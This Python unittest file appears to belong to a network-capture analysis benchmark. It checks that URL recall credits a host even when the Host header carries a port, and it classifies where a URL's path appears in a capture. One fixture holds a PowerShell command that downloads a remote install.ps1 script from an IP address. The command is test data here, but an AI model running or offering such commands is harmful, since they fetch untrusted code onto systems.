#!/usr/bin/env python3
"""A parsed request is credited to the URL it answered, even when the Host header carries a port.

The URL recall rule asks whether the report named a published URL's host, and it compared that host
with the names the parsed sections produce. An HTTP Host header carries the port whenever it is not
the scheme's default - the 2026-12-10 exercise sent `Host: 83.141.88.113:8133` - while a URL's host is
the address alone, so three requests the tool had parsed were counted as "listed only as a
conversation endpoint", and the page explained them with a claim that was not true: that their paths
were never in the capture.

These cases are the rule both ways round: a Host header with a port names the address through the
same `surface()` the measurement uses, and a name that is not in the parsed sections is still not
credited to anything. The detectors are stubbed out here, because what is under test is the wiring
between a parsed HTTP record and the recall record, not the findings.
"""
from __future__ import annotations

import os
import sys
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "bench"))

import measure  # noqa: E402

URL = "http://83.141.88.113:8133/api/t"


class Analysis:
    """The parts of an analysis `surface()` reads, and nothing else."""

    def __init__(self, http):
        self.dns, self.tls, self.files, self.http = [], [], [], http

    class Flows:
        flows: dict = {}

    flows = Flows()


def names_from(http):
    with mock.patch.object(measure, "build_findings", lambda a: []):
        names, _ips, _findings = measure.surface(Analysis(http))
    return names


class ThePath(unittest.TestCase):
    """The path is a separate observable from the host, and its four kinds must not merge.

    Measured 2027-01-02 on the 2026 corpus: of 49 published URLs, 15 are a root path, 10 carry their
    path as a parsed cleartext request, 1 has it inside another cleartext payload, and 23 have it
    nowhere in the capture. Before this rule the record said only "the path is not in the capture"
    for 44 of them, which was true for 23.
    """

    def record(self, url, raw=b"", requests=()):
        return measure.url_recall(raw, {"83.141.88.113"}, [url],
                                  endpoints={"83.141.88.113"}, requests=list(requests))[0]

    def test_a_cleartext_request_carrying_the_path_is_credited(self):
        r = self.record("http://83.141.88.113:8133/api/t",
                        requests=[("83.141.88.113", "/api/t")])
        self.assertEqual(r["path_kind"], "path seen as a request target")
        self.assertTrue(r["path_in_capture"])
        self.assertEqual(r["path"], "/api/t")

    def test_a_path_written_inside_a_body_is_credited_with_its_own_kind(self):
        r = self.record("http://83.141.88.113:8133/install.ps1",
                        raw=b"powershell -c iwr http://83.141.88.113:8133/install.ps1")
        self.assertEqual(r["path_kind"], "path seen inside a cleartext body")
        self.assertTrue(r["path_in_capture"])

    def test_a_root_path_is_the_host_and_nothing_more(self):
        r = self.record("http://83.141.88.113:8133/")
        self.assertEqual(r["path_kind"], "root path: the host is the whole observable")
        self.assertTrue(r["path_in_capture"])

    def test_a_path_the_capture_never_shows_says_so(self):
        r = self.record("https://83.141.88.113:8133/secret/beacon.js")
        self.assertEqual(r["path_kind"], "path not in the capture")
        self.assertFalse(r["path_in_capture"])

    def test_a_path_of_three_characters_is_not_evidence(self):
        # "/dl" turning up in a capture by accident is not the capture showing the path, so a path
        # that short is never counted as seen in a body.
        r = self.record("http://83.141.88.113:8133/dl", raw=b"x/dl/y")
        self.assertEqual(r["path_kind"], "path not in the capture")


class HostWithAPort(unittest.TestCase):
    def test_a_host_header_with_a_port_names_the_address(self):
        names = names_from([{"host": "83.141.88.113:8133", "target": "/api/t", "method": "POST"}])
        record = measure.url_recall(b"", names, [URL], endpoints={"83.141.88.113"})[0]
        self.assertTrue(record["surfaced_in_parsed_section"])
        self.assertFalse(record["surfaced_as_flow_endpoint_only"])
        self.assertEqual(record["where"], "parsed section")

    def test_the_control_a_host_the_report_never_parsed_is_not_credited(self):
        names = names_from([{"host": "other.example:8133", "target": "/api/t", "method": "POST"}])
        record = measure.url_recall(b"", names, [URL], endpoints={"83.141.88.113"})[0]
        self.assertFalse(record["surfaced_in_parsed_section"])
        self.assertTrue(record["surfaced_as_flow_endpoint_only"])
        self.assertEqual(record["where"], "flow endpoint only")

    def test_a_bracketed_ipv6_host_keeps_its_address(self):
        self.assertEqual(measure._host_only("[2001:db8::1]:8080"), "[2001:db8::1]")
        self.assertEqual(measure._host_only("Example.COM.:8080"), "example.com")
        self.assertEqual(measure._host_only("example.com"), "example.com")


if __name__ == "__main__":
    unittest.main()
